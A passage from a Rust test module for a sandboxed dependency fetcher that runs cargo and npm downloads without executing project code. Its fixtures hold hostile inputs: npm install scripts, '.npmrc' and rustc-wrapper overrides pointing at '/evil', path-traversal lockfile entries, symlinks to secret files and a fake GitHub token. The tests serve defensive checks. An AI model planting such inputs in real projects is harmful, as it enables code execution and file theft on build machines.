            if args(cmd).contains(&"--offline".to_string()) {
                let gaps = hgl_ai_seatbelt::deps::cargo_gaps(&home, &lock).unwrap();
                return if gaps.missing.is_empty() {
                    ok()
                } else {
                    exit(101)
                };
            }
            let reg = home.join("registry/cache/index.crates.io-1949cf8c6b5b557f");
            fs::create_dir_all(&reg).unwrap();
            for line in lock.lines().filter_map(|l| l.strip_prefix("name = \"")) {
                let name = line.trim_end_matches('"');
                if name != "x" {
                    fs::write(reg.join(format!("{name}-1.0.0.crate")), CRATE).unwrap();
                }
            }
            ok()
        }
    }

    fn ran(log: &std::cell::RefCell<Vec<String>>) -> impl FnMut(&Command) + '_ {
        move |cmd| {
            let a = args(cmd);
            log.borrow_mut().push(
                if a.contains(&"--offline".to_string()) {
                    "offline"
                } else {
                    "online"
                }
                .into(),
            );
        }
    }

    fn fetch_all(f: &Fixture, log: &std::cell::RefCell<Vec<String>>) -> Result<(), String> {
        let mut cargo = cargo(&f.paths.cargo_home, &f.paths.src);
        let mut note = ran(log);
        run(
            plan(&f.paths, &tools())?,
            &f.logs,
            &Cancel::default(),
            |cmd, l| {
                note(cmd);
                cargo(cmd, l)
            },
        )
    }

    #[test]
    fn cargo_fetch_runs_outside_the_checkout_with_a_clean_environment() {
        let f = fixture();
        let plan = plan(&f.paths, &tools()).unwrap();
        assert_eq!(plan.len(), 1);
        for (cmd, offline) in [(&plan[0].offline, true), (&plan[0].online, false)] {
            assert_eq!(cmd.get_program(), "/usr/bin/env");
            let a = args(cmd);
            assert_eq!(a[0], "-i");
            let cargo_home = format!("CARGO_HOME={}", f.paths.cargo_home.display());
            assert!(a.contains(&cargo_home));
            let home = format!("HOME={}", f.paths.scratch.join("home").display());
            assert!(a.contains(&home), "{a:?}");
            let program = a.iter().position(|x| x == "/fixture/bin/cargo").unwrap();
            // Only NAME=VALUE pairs before the program: no inherited variable carries a
            // credential, and the program itself is the builder's.
            assert!(a[1..program].iter().all(|x| x.contains('=')));
            let mut want = vec!["fetch".to_string(), "--locked".into()];
            if offline {
                want.push("--offline".into());
            }
            want.push("--manifest-path".into());
            want.push(f.paths.src.join("Cargo.toml").display().to_string());
            assert_eq!(a[program + 1..], want);
            // The checkout's .cargo/config.toml and rust-toolchain.toml are found from
            // the working directory: it is the fetch cache's, not the checkout's.
            let cwd = cmd.get_current_dir().unwrap();
            assert_eq!(cwd, f.paths.scratch);
            assert!(!cwd.starts_with(f.paths.src.parent().unwrap()));
        }
    }

    /// hgl-ai#559 review (r5 1, bot P1): the fetch's Cargo home, npm cache and scratch
    /// are the fetch cache's, never under the step cache the profile makes writable.
    #[test]
    fn the_fetch_writes_nothing_a_step_can_write() {
        let f = fixture();
        let step_cache = hgl_ai_seatbelt::builder_cache(&f.home());
        for own in [&f.paths.cargo_home, &f.paths.npm_cache, &f.paths.scratch] {
            assert!(!own.starts_with(&step_cache), "{}", own.display());
            assert!(own.starts_with(hgl_ai_seatbelt::fetch_cache(&f.home())));
        }
        assert!(!hgl_ai_seatbelt::fetch_cache(&f.home()).starts_with(&step_cache));
        assert!(!step_cache.starts_with(hgl_ai_seatbelt::fetch_cache(&f.home())));
    }

    #[test]
    fn a_complete_cache_is_checked_offline_and_not_fetched() {
        let f = fixture();
        let log = std::cell::RefCell::new(Vec::new());
        fetch_all(&f, &log).unwrap();
        assert_eq!(*log.borrow(), ["offline", "online", "offline"]);
        log.borrow_mut().clear();
        fetch_all(&f, &log).unwrap();
        assert_eq!(*log.borrow(), ["offline"]);
    }

    #[test]
    fn a_scripted_lockfile_change_is_fetched_again() {
        let f = fixture();
        let log = std::cell::RefCell::new(Vec::new());
        fetch_all(&f, &log).unwrap();
        // main moved on: a new crate is fetched before any step runs.
        fs::write(f.paths.src.join("Cargo.lock"), cargo_lock(&["itoa", "new"])).unwrap();
        log.borrow_mut().clear();
        fetch_all(&f, &log).unwrap();
        assert_eq!(*log.borrow(), ["offline", "online", "offline"]);
    }

    /// hgl-ai#559 review (r5 2): data removed after a fetch is fetched again; no record
    /// of the earlier fetch can say otherwise.
    #[test]
    fn removed_dependency_data_is_fetched_again() {
        let f = fixture();
        let log = std::cell::RefCell::new(Vec::new());
        fetch_all(&f, &log).unwrap();
        fs::remove_dir_all(f.paths.cargo_home.join("registry")).unwrap();
        log.borrow_mut().clear();
        fetch_all(&f, &log).unwrap();
        assert_eq!(*log.borrow(), ["offline", "online", "offline"]);
    }

    /// A download that does not match the lockfile is not counted: the fetch goes online
    /// (nothing is removed; a real Cargo keeping the bad copy then makes the build
    /// not-run, naming the package).
    #[test]
    fn a_corrupt_download_is_not_counted_and_fetched_again() {
        let f = fixture();
        let log = std::cell::RefCell::new(Vec::new());
        fetch_all(&f, &log).unwrap();
        let file = f
            .paths
            .cargo_home
            .join("registry/cache/index.crates.io-1949cf8c6b5b557f/itoa-1.0.0.crate");
        fs::write(&file, b"tampered").unwrap();
        log.borrow_mut().clear();
        fetch_all(&f, &log).unwrap();
        assert_eq!(*log.borrow(), ["offline", "online", "offline"]);
        assert_eq!(fs::read(&file).unwrap(), CRATE);
    }

    /// hgl-ai#559 r5 round 2 (1): a lockfile naming a path out of the registry is
    /// refused before anything is read, removed or run.
    #[test]
    fn a_lockfile_path_out_of_the_registry_is_refused_and_removes_nothing() {
        let f = fixture();
        let victim = f.dir.path().join("victim-1.0.0.crate");
        fs::write(&victim, b"keep").unwrap();
        fs::create_dir_all(
            f.paths
                .cargo_home
                .join("registry/cache/index.crates.io-1949cf8c6b5b557f"),
        )
        .unwrap();
        let lock =
            cargo_lock(&["itoa"]).replace("name = \"itoa\"", "name = \"../../../../../../victim\"");
        fs::write(f.paths.src.join("Cargo.lock"), lock).unwrap();
        let err = plan(&f.paths, &tools()).err().unwrap();
        assert_eq!(
            err,
            "Cargo.lock: a package name or version no registry allows"
        );
        assert_eq!(fs::read(&victim).unwrap(), b"keep");
    }

    #[test]
    fn a_fetch_that_leaves_a_package_missing_is_an_error() {
        let f = fixture();
        let err = run(
            plan(&f.paths, &tools()).unwrap(),
            &f.logs,
            &Cancel::default(),
            |_, _| ok(),
        )
        .unwrap_err();
        assert!(
            err.starts_with(
                "cargo: 1 locked package(s) missing or not matching the lockfile after the fetch, first itoa 1.0.0"
            ),
            "{err}"
        );
    }

    #[test]
    fn a_network_failure_is_reported() {
        let f = fixture();
        let err = run(
            plan(&f.paths, &tools()).unwrap(),
            &f.logs,
            &Cancel::default(),
            |_, log| {
                fs::write(
                    log,
                    "    Updating crates.io index\nerror: Could not resolve host: index.crates.io\n",
                )
                .unwrap();
                exit(101)
            },
        )
        .unwrap_err();
        assert!(err.starts_with("cargo: exit 101"), "{err}");
        assert!(err.contains("Could not resolve host"), "{err}");
        assert!(err.ends_with("(log fetch-cargo.log)"), "{err}");
        assert!(f.logs.join("fetch-cargo-offline.log").is_file());
    }

    #[test]
    fn a_failure_line_is_redacted() {
        let f = fixture();
        let err = run(
            plan(&f.paths, &tools()).unwrap(),
            &f.logs,
            &Cancel::default(),
            |_, log| {
                fs::write(
                    log,
                    "error: token ghp_abcdefghijklmnopqrstuvwxyz0123456789 refused\x1b[31m\n",
                )
                .unwrap();
                exit(1)
            },
        )
        .unwrap_err();
        assert!(
            !err.contains("ghp_abcdefghijklmnopqrstuvwxyz0123456789"),
            "{err}"
        );
        assert!(!err.contains('\x1b'), "{err}");
    }

    #[test]
    fn missing_cargo_is_an_error_not_a_silent_skip() {
        let f = fixture();
        let err = plan(&f.paths, &Tools::default()).err().unwrap();
        assert!(err.contains("cargo is not on PATH"), "{err}");
    }

    /// A web package whose lockfile names a remote, a `file:` tarball and a linked
    /// directory; npm configuration at the checkout root, the package and inside the
    /// linked directory (which overlaps the staged tree).
    fn web(f: &Fixture) -> PathBuf {
        let src = &f.paths.src;
        let web = src.join("crates/console/web");
        fs::create_dir_all(web.join("lib/node_modules/x")).unwrap();
        fs::create_dir_all(src.join("crates/console/vendor")).unwrap();
        fs::write(
            web.join("package.json"),
            r#"{"scripts":{"preinstall":"touch pwned","postinstall":"touch pwned"}}"#,
        )
        .unwrap();
        fs::write(
            web.join("package-lock.json"),
            serde_json::json!({
                "name": "web", "lockfileVersion": 3,
                "packages": {
                    "": {"name": "web"},
                    "node_modules/remote": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/remote/-/remote-1.0.0.tgz"},
                    "node_modules/local": {"version": "1.0.0", "resolved": "file:../vendor/local-1.0.0.tgz"},
                    "node_modules/lib": {"resolved": "lib", "link": true},
                    "lib": {"name": "lib", "version": "0.1.0"}
                }
            })
            .to_string(),
        )
        .unwrap();
        for npmrc in [
            src.join(".npmrc"),
            web.join(".npmrc"),
            web.join("lib/.npmrc"),
        ] {
            fs::write(npmrc, "git=/evil\nlogs-dir=/evil\n").unwrap();
        }
        fs::write(web.join("lib/package.json"), "{}").unwrap();
        fs::write(web.join("lib/index.js"), "").unwrap();
        fs::write(web.join("lib/node_modules/x/big"), "").unwrap();
        fs::write(src.join("crates/console/vendor/local-1.0.0.tgz"), "local").unwrap();
        // node_modules and dot directories hold no lockfile of the checkout's own.
        for skipped in ["node_modules/dep", ".hidden"] {
            fs::create_dir_all(web.join(skipped)).unwrap();
            fs::write(web.join(skipped).join("package-lock.json"), "{}").unwrap();
        }
        web
    }

    /// hgl-ai#559 r5 round 2 (2, 5): npm runs in a copy of the whole checkout, so any
    /// lockfile version finds its local inputs, without one `.npmrc` (also where an
    /// input overlaps the working directory), and with empty user and global
    /// configuration of the builder's own.
    #[test]
    fn npm_stages_the_checkout_without_configuration() {
        let f = fixture();
        let web = web(&f);
        let plan = plan(&f.paths, &tools()).unwrap();
        let npm: Vec<_> = plan.iter().filter(|p| p.what.starts_with("npm")).collect();
        assert_eq!(npm.len(), 1);
        assert_eq!(npm[0].what, "npm crates/console/web");
        let stage = npm[0].stage.as_ref().unwrap();
        assert!(!stage.root.starts_with(f.paths.src.parent().unwrap()));
        for (cmd, offline) in [(&npm[0].offline, true), (&npm[0].online, false)] {
            let a = args(cmd);
            for want in [
                "npm_config_ignore_scripts=true".to_string(),
                format!("npm_config_cache={}", f.paths.npm_cache.display()),
                format!(
                    "npm_config_userconfig={}",
                    f.paths.scratch.join("npm-userconfig").display()
                ),
                format!(
                    "npm_config_globalconfig={}",
                    f.paths.scratch.join("npm-globalconfig").display()
                ),
            ] {
                assert!(a.contains(&want), "{want}: {a:?}");
            }
            let program = a.iter().position(|x| x == "/fixture/bin/npm").unwrap();
            let mut want = vec!["ci", "--ignore-scripts", "--no-audit", "--no-fund"];
            if offline {
                want.push("--offline");
            }
            assert_eq!(a[program + 1..], want);
            assert_eq!(
                cmd.get_current_dir(),
                Some(stage.root.join("crates/console/web").as_path())
            );
        }
        let src = &f.paths.src;
        let staged: Vec<_> = stage.files.iter().map(|(from, _)| from.clone()).collect();
        for input in [
            src.join("crates/console/vendor/local-1.0.0.tgz"),
            web.join("lib/index.js"),
            web.join("lib/package.json"),
            web.join("package-lock.json"),
            web.join("package.json"),
            src.join("Cargo.lock"),
        ] {
            assert!(staged.contains(&input), "{}", input.display());
        }
        for (from, to) in &stage.files {
            assert_ne!(from.file_name().unwrap(), ".npmrc", "{}", from.display());
            assert!(!from.components().any(|c| c.as_os_str() == "node_modules"));
            assert_eq!(to, &stage.root.join(from.strip_prefix(src).unwrap()));
        }
    }

    /// Bot review 6123469706 (1): a Git dependency is prepared by a nested npm under the
    /// downloaded repository's own `.npmrc`, so no lockfile naming one is fetched, in
    /// any lockfile version or in an `npm-shrinkwrap.json` beside a clean lockfile.
    #[test]
    fn npm_git_sources_are_refused_before_npm_runs() {
        let f = fixture();
        let web = web(&f);
        let lock = web.join("package-lock.json");
        let clean = fs::read_to_string(&lock).unwrap();
        for (file, text) in [
            (
                "package-lock.json",
                serde_json::json!({"lockfileVersion": 3, "packages": {
                    "": {}, "node_modules/g": {"resolved": "git+ssh://git@example.invalid/g.git#0123"}
                }}),
            ),
            (
                "package-lock.json",
                serde_json::json!({"lockfileVersion": 1, "dependencies": {
                    "a": {"version": "1.0.0", "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
                          "dependencies": {"g": {"version": "github:owner/g#0123"}}}
                }}),
            ),
            (
                "npm-shrinkwrap.json",
                serde_json::json!({"lockfileVersion": 3, "packages": {
                    "": {}, "node_modules/g": {"resolved": "GIT+https://example.invalid/g.git#0123"}
                }}),
            ),
        ] {
            fs::write(&lock, &clean).unwrap();
            let _ = fs::remove_file(web.join("npm-shrinkwrap.json"));
            fs::write(web.join(file), text.to_string()).unwrap();
            let err = plan(&f.paths, &tools()).err().unwrap();
            assert!(
                err.contains("has a source the fetch does not take (git or other)"),
                "{file}: {err}"
            );
        }
        // Registry and other tarballs, local files, aliases and links are taken.
        for ok in [
            "https://registry.npmjs.org/a/-/a-1.0.0.tgz",
            "http://mirror.invalid/a.tgz",
            "file:../vendor/a.tgz",
            "npm:a@1.0.0",
            "lib",
            "1.0.0",
        ] {
            assert!(npm_source_ok(ok), "{ok}");
        }
        for bad in [
            "git+https://x/y.git#1",
            "git://x/y",
            "github:o/r",
            "gitlab:o/r",
            "bitbucket:o/r",
            "gist:1",
        ] {
            assert!(!npm_source_ok(bad), "{bad}");
        }
    }

    /// Bot review 6123469706 (2): a case-insensitive volume opens `.NPMRC` for
    /// `.npmrc`; no case of it is staged.
    #[test]
    fn no_case_of_npmrc_is_staged() {
        let f = fixture();
        let web = web(&f);
        for name in [".NPMRC", ".Npmrc", ".npmRC"] {
            let dir = web.join(format!(
                "case{}",
                name.len() + name.chars().filter(|c| c.is_ascii_uppercase()).count()
            ));
            fs::create_dir_all(&dir).unwrap();
            fs::write(dir.join(name), "git=/evil\n").unwrap();
        }
        fs::create_dir_all(web.join("NODE_MODULES/x")).unwrap();
        fs::write(web.join("NODE_MODULES/x/f"), "").unwrap();
        let plan = plan(&f.paths, &tools()).unwrap();
        let stage = plan[1].stage.as_ref().unwrap();
        for (from, _) in &stage.files {
            let name = from.file_name().unwrap().to_string_lossy().to_lowercase();
            assert_ne!(name, ".npmrc", "{}", from.display());
            assert!(
                !from.to_string_lossy().contains("NODE_MODULES"),
                "{}",
                from.display()
            );
        }
        assert!(is_npm_config(std::ffi::OsStr::new(".NpMrC")));
        assert!(!is_npm_config(std::ffi::OsStr::new(".npmrc.bak")));
    }

    /// A scripted `npm ci` in `cwd`: installs every package of its lockfile's map,
    /// `filter` deciding which.
    fn install_if(cwd: &Path, filter: impl Fn(&serde_json::Value) -> bool) {
        let Ok(text) = fs::read(cwd.join("package-lock.json")) else {
            return;
        };
        let lock: serde_json::Value = serde_json::from_slice(&text).unwrap_or_default();
        for (key, entry) in lock
            .get("packages")
            .and_then(|p| p.as_object())
            .into_iter()
            .flatten()
        {
            if key.starts_with("node_modules/") && filter(entry) {
                fs::create_dir_all(cwd.join(key)).unwrap();
            }
        }
    }

    fn install(cwd: &Path) {
        install_if(cwd, |_| true)
    }

    fn platform_lock() -> serde_json::Value {
        serde_json::json!({"lockfileVersion": 3, "packages": {
            "": {},
            "node_modules/dep": {"resolved": "https://registry.npmjs.org/dep/-/dep-1.0.0.tgz"},
            "node_modules/@x/binding-android-arm-eabi": {"resolved": "https://registry.npmjs.org/a.tgz", "optional": true, "os": ["android"], "cpu": ["arm"]},
            "node_modules/@x/binding-darwin-arm64": {"resolved": "https://registry.npmjs.org/b.tgz", "optional": true, "os": ["darwin"], "cpu": ["arm64"]},
            "node_modules/@x/binding-linux-x64-gnu": {"resolved": "https://registry.npmjs.org/c.tgz", "optional": true, "os": ["linux"], "cpu": ["x64"], "libc": ["glibc"]},
            "node_modules/@x/binding-linux-x64-musl": {"resolved": "https://registry.npmjs.org/d.tgz", "optional": true, "os": ["linux"], "cpu": ["x64"], "libc": ["musl"]},
            "node_modules/not-windows": {"resolved": "https://registry.npmjs.org/e.tgz", "optional": true, "os": ["!win32"]}
        }})
    }

    /// hgl-ai#559 r5 round 3 (4) and bot 6123308622: the installed tree must hold every
    /// package this host is eligible for, optional ones included; another platform's
    /// optional packages may be absent.
    #[test]
    fn npm_missing_counts_this_hosts_optional_packages_only() {
        let dir = tempfile::tempdir().unwrap();
        let lock = platform_lock();
        let mac = ("darwin", "arm64");
        assert_eq!(
            npm_missing(dir.path(), &lock, mac),
            [
                "node_modules/@x/binding-darwin-arm64",
                "node_modules/dep",
                "node_modules/not-windows"
            ]
        );
        assert_eq!(
            npm_missing(dir.path(), &lock, ("linux", "x64")),
            [
                "node_modules/@x/binding-linux-x64-gnu",
                "node_modules/dep",
                "node_modules/not-windows"
            ]
        );
        assert_eq!(
            npm_missing(dir.path(), &lock, ("win32", "x64")),
            ["node_modules/dep"]
        );
        for key in [
            "node_modules/dep",
            "node_modules/@x/binding-darwin-arm64",
            "node_modules/not-windows",
        ] {
            fs::create_dir_all(dir.path().join(key)).unwrap();
        }
        assert!(npm_missing(dir.path(), &lock, mac).is_empty());
        // A version 1 lockfile: its non-optional top-level packages.
        let v1 = serde_json::json!({"lockfileVersion": 1, "dependencies": {
            "dep": {"version": "1.0.0"}, "fsevents": {"version": "2.0.0", "optional": true},
            "absent": {"version": "1.0.0"}
        }});
        assert_eq!(npm_missing(dir.path(), &v1, mac), ["node_modules/absent"]);
    }

    /// r5 round 3 (4): an offline `npm ci` that exits 0 having skipped this host's
    /// optional binding is not enough; the fetch goes online, and then has it.
    #[test]
    fn an_offline_success_that_left_a_host_package_out_fetches_online() {
        let f = fixture();
        web(&f);
        let web_lock = f.paths.src.join("crates/console/web/package-lock.json");
        let mut lock = platform_lock();
        lock["packages"]["node_modules/@x/binding-here"] = serde_json::json!({
            "resolved": "https://registry.npmjs.org/h.tgz", "optional": true,
            "os": [npm_host().0], "cpu": [npm_host().1]
        });
        fs::write(&web_lock, lock.to_string()).unwrap();
        let fetches = plan(&f.paths, &tools()).unwrap();
        let mut cargo = cargo(&f.paths.cargo_home, &f.paths.src);
        let seen = std::cell::RefCell::new(Vec::new());
        let online = std::cell::Cell::new(false);
        run(fetches, &f.logs, &Cancel::default(), |cmd, log| {
            let a = args(cmd);
            if !a.contains(&"/fixture/bin/npm".to_string()) {
                return cargo(cmd, log);
            }
            let cwd = cmd.get_current_dir().unwrap();
            if a.contains(&"--offline".to_string()) {
                seen.borrow_mut().push("offline");
                // Offline, npm skips any optional package it has not cached.
                let all = online.get();
                install_if(cwd, |e| all || e.get("optional").is_none());
            } else {
                seen.borrow_mut().push("online");
                online.set(true);
                install(cwd);
            }
            ok()
        })
        .unwrap();
        assert_eq!(*seen.borrow(), ["offline", "online", "offline"]);
    }

    /// r5 round 3 (3): a local path an npm lockfile names must stay in the checkout.
    #[test]
    fn npm_local_paths_outside_the_checkout_are_refused() {
        let f = fixture();
        let web = web(&f);
        let lock = web.join("package-lock.json");
        for text in [
            serde_json::json!({"lockfileVersion": 3, "packages": {"": {}, "node_modules/a": {"resolved": "file:/Users/x/secret.tgz"}}}),
            serde_json::json!({"lockfileVersion": 3, "packages": {"": {}, "node_modules/a": {"resolved": "file:../../../../../outside.tgz"}}}),
            serde_json::json!({"lockfileVersion": 3, "packages": {"": {}, "node_modules/a": {"resolved": "../../../../../outside", "link": true}}}),
            serde_json::json!({"lockfileVersion": 3, "packages": {"": {}, "../../../../../outside": {"name": "o"}}}),
            serde_json::json!({"lockfileVersion": 1, "dependencies": {"a": {"version": "file:../../../../../outside.tgz"}}}),
            serde_json::json!({"lockfileVersion": 1, "dependencies": {"a": {"version": "file:~/secret.tgz"}}}),
        ] {
            fs::write(&lock, text.to_string()).unwrap();
            let err = plan(&f.paths, &tools()).err().unwrap();
            assert!(
                err.ends_with("names a local path outside the checkout"),
                "{text}: {err}"
            );
        }
        // Inside the checkout, even by climbing out of the package first, is fine.
        fs::write(
            &lock,
            serde_json::json!({"lockfileVersion": 3, "packages": {"": {}, "node_modules/a": {"resolved": "file:../vendor/local-1.0.0.tgz"}}}).to_string(),
        )
        .unwrap();
        assert!(plan(&f.paths, &tools()).is_ok());
    }

    /// r5 round 3 (1): the staging volume's own lookup decides; a `.npmrc` that
    /// resolves in a staged directory, by any name, stops the fetch.
    #[test]
    fn a_staged_npmrc_found_by_lookup_stops_the_fetch() {
        let f = fixture();
        let from = f.dir.path().join("config");
        fs::write(&from, "git=/evil\n").unwrap();
        let root = f.paths.scratch.join("stage");
        let stage = Stage {
            root: root.clone(),
            files: vec![(from, root.join("web/.npmrc"))],
        };
        assert_eq!(
            copy_stage(&stage).unwrap_err(),
            "staging: npm configuration resolves in the staged checkout"
        );
    }

    /// r5 round 3 (8): an unrelated large file in the checkout does not stop npm.
    #[test]
    fn a_large_unrelated_file_is_staged() {
        let f = fixture();
        web(&f);
        let big = f.paths.src.join("assets/video.bin");
        fs::create_dir_all(big.parent().unwrap()).unwrap();
        fs::File::create(&big).unwrap().set_len(65 << 20).unwrap();
        let plan = plan(&f.paths, &tools()).unwrap();
        let stage = plan[1].stage.as_ref().unwrap();
        copy_stage(stage).unwrap();
        assert_eq!(
            fs::metadata(stage.root.join("assets/video.bin"))
                .unwrap()
                .len(),
            65 << 20
        );
    }

    /// hgl-ai#559 r5 round 2 (3, 4): npm itself judges what this host needs. Every npm
    /// lockfile is checked offline, whatever it holds (one with only an optional
    /// package for another platform included); a fetch whose offline recheck still fails
    /// is an error, never a pass.
    #[test]
    fn every_npm_lockfile_is_checked_offline_by_npm() {
        let f = fixture();
        web(&f);
        fs::write(
            f.paths.src.join("crates/console/web/package-lock.json"),
            serde_json::json!({"lockfileVersion": 3, "packages": {
                "": {}, "node_modules/android": {"resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz", "optional": true, "os": ["android"]}
            }})
            .to_string(),
        )
        .unwrap();
        let fetches = plan(&f.paths, &tools()).unwrap();
        assert_eq!(fetches.len(), 2);
        let mut cargo = cargo(&f.paths.cargo_home, &f.paths.src);
        let seen = std::cell::RefCell::new(Vec::new());
        let err = run(fetches, &f.logs, &Cancel::default(), |cmd, log| {
            let a = args(cmd);
            if !a.contains(&"/fixture/bin/npm".to_string()) {
                return cargo(cmd, log);
            }
            let offline = a.contains(&"--offline".to_string());
            seen.borrow_mut()
                .push(if offline { "offline" } else { "online" });
            if offline { exit(1) } else { ok() }
        })
        .unwrap_err();
        assert_eq!(*seen.borrow(), ["offline", "online", "offline"]);
        assert!(
            err.starts_with(
                "npm crates/console/web: not available offline after the fetch: exit 1"
            ),
            "{err}"
        );
    }

    #[test]
    fn the_staged_copy_is_made_once_and_removed_after_the_fetch() {
        let f = fixture();
        web(&f);
        fs::create_dir_all(f.paths.src.join("docs")).unwrap();
        fs::write(f.paths.src.join("docs/package.json"), "{}").unwrap();
        fs::write(f.paths.src.join("docs/package-lock.json"), "{}").unwrap();
        let fetches = plan(&f.paths, &tools()).unwrap();
        assert_eq!(fetches.len(), 3);
        let root = fetches[1].stage.as_ref().unwrap().root.clone();
        let mut cargo = cargo(&f.paths.cargo_home, &f.paths.src);
        let marker = root.join("made-by-the-first-npm-run");
        run(fetches, &f.logs, &Cancel::default(), |cmd, log| {
            let Some(cwd) = cmd.get_current_dir().filter(|c| c.starts_with(&root)) else {
                return cargo(cmd, log);
            };
            assert_eq!(
                fs::read(root.join("crates/console/vendor/local-1.0.0.tgz")).unwrap(),
                b"local"
            );
            assert!(!cwd.join(".npmrc").exists());
            assert!(!root.join(".npmrc").exists());
            assert!(!cwd.join("lib/node_modules").exists());
            if cwd.ends_with("docs") {
                assert!(marker.exists(), "the stage was copied again");
            } else {
                fs::write(&marker, "").unwrap();
            }
            install(cwd);
            ok()
        })
        .unwrap();
        assert!(!root.exists());
    }

    #[test]
    fn npm_without_npm_is_skipped() {
        let f = fixture();
        web(&f);
        let t = Tools {
            npm: None,
            ..tools()
        };
        let plan = plan(&f.paths, &t).unwrap();
        assert_eq!(
            plan.iter().map(|p| p.what.as_str()).collect::<Vec<_>>(),
            ["cargo"]
        );
    }

    #[test]
    fn a_symlink_out_of_the_checkout_is_refused() {
        let f = fixture();
        let secret = f.paths.src.parent().unwrap().join("secret");
        fs::write(&secret, "SUAKEY").unwrap();
        let member = f.paths.src.join("crates/evil");
        fs::create_dir_all(&member).unwrap();
        std::os::unix::fs::symlink(&secret, member.join("Cargo.toml")).unwrap();
        let err = plan(&f.paths, &tools()).err().unwrap();
        assert_eq!(
            err,
            "crates/evil/Cargo.toml is a symlink out of the checkout"
        );
        // A link inside the checkout, and one to nothing, are fine.
        fs::remove_file(member.join("Cargo.toml")).unwrap();
        std::os::unix::fs::symlink("../../Cargo.toml", member.join("Cargo.toml")).unwrap();
        std::os::unix::fs::symlink("/nonexistent/x", member.join("dangling")).unwrap();
        assert!(plan(&f.paths, &tools()).is_ok());
    }

    #[test]
    fn a_symlinked_lockfile_is_refused() {
        let f = fixture();
        let outside = f.paths.src.parent().unwrap().join("lock");
        fs::write(&outside, "secret").unwrap();
        fs::remove_file(f.paths.src.join("Cargo.lock")).unwrap();
        std::os::unix::fs::symlink(&outside, f.paths.src.join("Cargo.lock")).unwrap();
        assert!(plan(&f.paths, &tools()).is_err());
    }

    #[test]
    fn a_fetch_directory_inside_the_checkout_is_refused() {
        let mut f = fixture();
        f.paths.scratch = f.paths.src.join("tmp");
        assert!(plan(&f.paths, &tools()).is_err());
        let mut f = fixture();
        f.paths.cargo_home = f.paths.src.join(".cargo-home");
        assert!(plan(&f.paths, &tools()).is_err());
    }

    #[test]
    fn a_cancelled_fetch_runs_nothing() {
        let f = fixture();
        let cancel = Cancel::default();
        cancel.cancel();
        let err = run(
            plan(&f.paths, &tools()).unwrap(),
            &f.logs,
            &cancel,
            |_, _| panic!("ran after cancel"),
        )
        .unwrap_err();
        assert_eq!(err, "stopped");
    }

    /// The step Cargo home's downloads are links to the fetch's; whatever a step put in
    /// their place (a directory of its own, a link elsewhere, a link for a parent) is
    /// replaced without following it.
    #[test]
    fn the_step_cargo_home_links_to_the_fetch_and_replaces_what_a_step_planted() {
        let f = fixture();
        let step = hgl_ai_seatbelt::builder_cache(&f.home()).join("cargo");
        let fetch = &f.paths.cargo_home;
        link_step_cargo_home(&step, fetch).unwrap();
        let check = || {
            for (sub, leaf) in SHARED {
                assert_eq!(
                    fs::read_link(step.join(sub).join(leaf)).unwrap(),
                    fetch.join(sub).join(leaf)
                );
            }
        };
        check();
        // Idempotent.
        link_step_cargo_home(&step, fetch).unwrap();
        check();
        // A step's own registry cache, and a link of its own for the index.
        let victim = f.dir.path().join("victim");
        fs::create_dir_all(victim.join("cache")).unwrap();
        fs::write(victim.join("keep"), "keep").unwrap();
        fs::remove_file(step.join("registry/cache")).unwrap();
        fs::create_dir(step.join("registry/cache")).unwrap();
        fs::write(step.join("registry/cache/poisoned.crate"), "x").unwrap();
        fs::remove_file(step.join("registry/index")).unwrap();
        std::os::unix::fs::symlink(&victim, step.join("registry/index")).unwrap();
        // A link in place of a parent directory.
        fs::rename(step.join("git"), f.dir.path().join("moved-git")).unwrap();
        std::os::unix::fs::symlink(&victim, step.join("git")).unwrap();
        // A step's config in its own home stays its own: the fetch never reads it.
        fs::write(
            step.join("config.toml"),
            "[build]\nrustc-wrapper = \"/evil\"\n",
        )
        .unwrap();
        link_step_cargo_home(&step, fetch).unwrap();
        check();
        assert!(fs::symlink_metadata(step.join("git")).unwrap().is_dir());
        assert_eq!(fs::read(victim.join("keep")).unwrap(), b"keep");
        assert!(victim.join("cache").is_dir());
        let left: Vec<_> = fs::read_dir(step.join("registry"))
            .unwrap()
            .flatten()
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| n.starts_with(".replaced-"))
            .collect();
        assert!(left.is_empty(), "{left:?}");
        assert!(!fetch.join("config.toml").exists());
    }

    /// Real `cargo fetch` and `npm ci` on a checkout whose build script, rustc wrapper
    /// (`.cargo/config.toml`) and package scripts would each leave a marker: none runs.
    #[cfg(feature = "integration-tests")]
    #[test]
    fn a_real_fetch_runs_no_project_code() {
        use std::os::unix::fs::PermissionsExt;
        let mut f = fixture();
        // As the builder passes it: the toolchain the account has, not a fresh install.
        f.paths.rustup_home = std::env::var_os("RUSTUP_HOME")
            .map(PathBuf::from)
            .or_else(|| std::env::var_os("HOME").map(|h| PathBuf::from(h).join(".rustup")))
            .filter(|p| p.is_dir());
        let src = &f.paths.src;
        let marker = f.paths.src.parent().unwrap().join("project-code-ran");
        let touch = format!("touch {}", marker.display());
        fs::write(
            src.join("Cargo.toml"),
            "[package]\nname = \"fixture\"\nversion = \"0.1.0\"\nedition = \"2021\"\nbuild = \"build.rs\"\n",
        )
        .unwrap();
        fs::write(
            src.join("Cargo.lock"),
            "# This file is automatically @generated by Cargo.\n# It is not intended for manual editing.\nversion = 3\n\n[[package]]\nname = \"fixture\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        fs::write(
            src.join("build.rs"),
            format!(
                "fn main() {{ std::fs::write({:?}, b\"build.rs\").unwrap(); }}\n",
                marker.display().to_string()
            ),
        )
        .unwrap();
        fs::create_dir_all(src.join("src")).unwrap();
        fs::write(src.join("src/lib.rs"), "").unwrap();
        let wrapper = src.join("wrapper.sh");
        fs::write(&wrapper, format!("#!/bin/sh\n{touch}\nexec \"$@\"\n")).unwrap();
        fs::set_permissions(&wrapper, fs::Permissions::from_mode(0o755)).unwrap();
        fs::create_dir_all(src.join(".cargo")).unwrap();
        fs::write(
            src.join(".cargo/config.toml"),
            format!(
                "[build]\nrustc-wrapper = {:?}\n",
                wrapper.display().to_string()
            ),
        )
        .unwrap();
        fs::write(
            src.join("package.json"),
            format!(
                "{{\"name\":\"fixture\",\"version\":\"1.0.0\",\"scripts\":{{\"preinstall\":\"{touch}\",\"install\":\"{touch}\",\"postinstall\":\"{touch}\",\"prepare\":\"{touch}\"}}}}"
            ),
        )
        .unwrap();
        fs::write(
